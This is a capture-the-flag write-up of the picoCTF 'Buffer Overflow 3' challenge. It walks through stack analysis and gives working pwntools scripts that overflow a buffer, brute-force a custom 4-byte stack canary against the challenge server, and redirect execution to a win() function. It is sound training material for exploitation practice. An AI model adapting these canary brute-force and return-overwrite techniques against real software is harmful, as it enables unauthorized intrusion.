---
title: "Buffer Overflow 3"
date: 2026-12-22
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 80
arch: "x86"
format: "ELF"
time: "2.5 hr"
minutes: 150
tags: ["canary", "brute force", "ret2win"]
class: ["Buffer overflow"]
---
`file vuln`
![screenshot](/img/crackmes/buffer-overflow-3/bc10a3cc06fcb3fb26354b1e77d19651.png)

`checksec vuln`
![screenshot](/img/crackmes/buffer-overflow-3/21b8f15e7bbc3e9b87a3cd8ff71d1098.png)

I tried to launch the program and it said this:
![screenshot](/img/crackmes/buffer-overflow-3/b3b2821d84b3d60bc2ec7d3bd9965311.png)

I am assuming the challenge has something to do with a canary now

after actually launching the program, we are prompted with typing in the number of bytes we want to write into the buffer and then the input:
![screenshot](/img/crackmes/buffer-overflow-3/6e9b37c0db8c993ce5ff8e18a1bb7d23.png)

Ironically enough, the `checksec vuln` told us that there is no canary, so this has to be something with manually installed canary I'd assume

Even though the challenge asks us for `How Many Bytes will You Write Into the Buffer?` the max it can take is 64:

![screenshot](/img/crackmes/buffer-overflow-3/68f3be79c0e2aee4bf448e0144a57d79.png)

and here it is while executing:

![screenshot](/img/crackmes/buffer-overflow-3/524d90a4d11864b438e6bd255b5aa6ce.png)

when inputting `cyclic 70`, the `qaaara` leaked into bash, and the size of the input before `qaara` was 64

Now that I analyzed the input of the binary, let's trace back and really look at the big image

First, there is indeed a `win()` function that I assume we can jump to if we are able to overflow into `ret`, now since there is no PIE or ASLR, we don't have to leak any addresses and can just quite literally do `p64(win())`, but we need the address instead of the `win()` of course

So now I think that this challenge is solely just about brute forcing the canary and then overwriting the return address

Looking through the `win()` function I saw that it opens `flag.txt` so I created a fake `flag.txt` in the directory of where I have the binary

the main problem is that `main()` executes in this order

1. read_canary()
2. vuln()

so first, `read_canary()` quite literally opens the `canary.txt` that we have created earlier and reads it:

![screenshot](/img/crackmes/buffer-overflow-3/0bab3bfeb01b5a9fdf0d948767e77b76.png)

that value then goes into the `&global_canary`

then, in `vuln()` 

![screenshot](/img/crackmes/buffer-overflow-3/6dd7b31d577db0565ad005e9c5f2896a.png)

as we can see it confirms my theory of reading exactly 64 bytes

so I wonder, what if for when it asks me `how many bytes` I just put more than 64, here's what happens if we put anything below 64 or exactly 64:

![screenshot](/img/crackmes/buffer-overflow-3/5c102111f8ff66bf30885178be74e1f7.png)

but here is what happens if put anything above 64:

![screenshot](/img/crackmes/buffer-overflow-3/0df5a452e3fe307cd27200a81f40d457.png)

it start detecting the canary being smashed, so that means if we bypass the canary then we can overwrite any return address, and from there we just simply return to `win()`

Okay so since my `canary.txt` literally begins with `this_is_my_canary`, I want to try just inputting `this` right after the 64th byte, exactly where the program starts checking for canary

so with `cyclic 64` and 200 bytes of writing into buffer we get this output:
![screenshot](/img/crackmes/buffer-overflow-3/95ccbf2ff82420357a9caf4b0c1e318c.png)


BUT, if we type in the first 4 letters of the canary instead, the program just executes normally:
![screenshot](/img/crackmes/buffer-overflow-3/16c96f975d0772760833e33b56cf6f74.png)

but also after doing some research, the canary on `i386` architecture systems, which are `x86` bit, the canary has to be exactly 4 bytes long

so I changed my `canary.txt` to just `this`

So, let's assemble the pwntools payload:

```python
#essentials
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/bufferOverflow/vuln')
context.arch = 'i386'
context.log_level = 'debug'
p = process(elf.path)

#offset
offset = b'A' * 64

#win address
win = p32(0x8049236)

#first 4 of the canary
canary = b'this'
```

but, I don't think that the distance between the canary and the return adress is zero, so we can't just

```python
payload = offset + canary + win
```

and if we do that now, nothing will happen

so let's find how far the return address sits after the canary

in pwndbg I started `file vuln` then `b vuln` and did `r` to start the program

then I stepped until I got past the read and executed `x/60wx $esp` to examine the memory and dump the live stack:

![screenshot](/img/crackmes/buffer-overflow-3/210fe86c52f72ff92cc09be3ffad55a7.png)

we see that `0x73696874` (which is our canary) is located at row `0xffffcea0` and it is at position 3, which is (quick guide on how to read the stack)

```
0xffffcea0:   0x000003e8   0x0804bff4   0x73696874   0x00000000
              ↑            ↑            ↑
            +0           +4           +8
          0xffffcea0   0xffffcea4   0xffffcea8   ← canary here
```

so that means, our canary is located at `0xffffcea8`, the zero is just replaced with the number which follow the column

I executed `info frame` and found the saved register of `eip` which was at `0xffffcebc`

![screenshot](/img/crackmes/buffer-overflow-3/1a0a96070eeedc7ce4da4eb7d6047169.png)


and if we do `0xffffcebc - 0xffffcea8`, we will get `= 0x14`, which is 20.

And now for the final step, since our canary is 4 bytes itself, we need to do 20 - 4, which gives us 16

and 16 is our junk volume between the canary and the address of where we can overwrite it and jump to `win()`

here is the final pwntools script

```
#essentials
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/bufferOverflow/vuln')
context.arch = 'i386'
context.log_level = 'debug'
p = process(elf.path)

#offset
offset = b'A' * 64

#win address
win = p32(0x8049236)

#junkforBase
junk = b'A' * 16

#first 4 of the canary
canary = b'this'

payload = offset + canary + junk + win

p.recvuntil(b'> ')
p.sendline(b'200')
p.recvuntil(b'Input> ')
p.sendline(payload)
print(p.recvall().decode())
```

and here is it's output:
![screenshot](/img/crackmes/buffer-overflow-3/8616c6fe8af0588b840ce9ce1439dde5.png)

Okay perfect, we got the flag on our local machine, but now we need to be able to get the flag on a remote connection.

One of the hints tells us that the canary loads a value from a file everytime it is launched, so that means we can brute force it with a simple nested loop, for the outer loop, we know that there is 4 bytes that we have to guess, and for the inner, there could be 256 possible values because one byte is 8 bits, and there could be 256 possible values via (0x00 - 0xff)

so the final remote connection script looks like this:

```python
from pwn import *
context.log_level = 'error'

def go(data):                          
    p = remote('xebec.cylabacademy.net', 38018)
    p.sendlineafter(b'> ', b'200')
    p.sendafter(b'Input> ', data)
    r = p.recvall(timeout=1)
    p.close()
    return r

offset = b'A' * 64                     # buffer -> canary
canary = b''
for _ in range(4):                     # canary is 4 bytes
    for g in range(256):               # try each value
        if b'Smashing' not in go(offset + canary + bytes([g])):
            canary += bytes([g])       # correct byte, keep it
            break

payload = offset + canary + b'A'*16 + p32(0x8049236)   # 64+4+16+4
print(go(payload).decode())
```

and after letting it run for a minute or two, it successfully brute forced the flag:

![screenshot](/img/crackmes/buffer-overflow-3/bab107e7a9fb9c0fa15d8917a4e2917e.png)
